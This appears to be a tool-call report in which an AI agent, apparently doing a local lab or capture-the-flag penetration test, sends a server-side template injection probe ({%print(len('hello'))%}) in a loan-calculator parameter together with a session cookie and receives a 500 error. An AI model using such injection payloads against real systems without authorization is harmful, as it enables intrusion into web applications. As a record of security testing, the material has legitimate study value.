# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: probe_len_function_availabilit
- **Call ID**: 3JD41drvtuTm5OrQs0Q7bj6ILLH

## Parameters

Parameter generation took **19.77s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal={%print(len('hello'))%}&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "redirect-times": 0,
    "show-request": "yes",
    "timeout": 10,
    "https": "auto"
  },
  "identifier": "probe_len_function_availability",
  "call_expectations": "~3s, success if 200 with loan_principal=5 (proves len() builtin works in template context); if 'not a number' then len exists but returns non-numeric somehow; if 'forbidden characters' then len keyword is blocked; if 500 then function call with arg syntax causes error"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%print(len('hello'))%}&payment=212.47&term=60
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (337 bytes):
GET /total_loan_payments?principal=%7B%25print%28len%28%27hello%27%29%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 197ns, connect: 215.289µs, server: 4.898149ms, total: 5.866533ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] request packet [size:337] saved to /home/djx/yakit-projects/temp/http-request-1639801759.txt
[info] response packet [size:530] saved to /home/djx/yakit-projects/temp/http-response-3102416865.txt
[info] response packet (530 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 03:01:55 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

``````````

## STDERR

(empty)
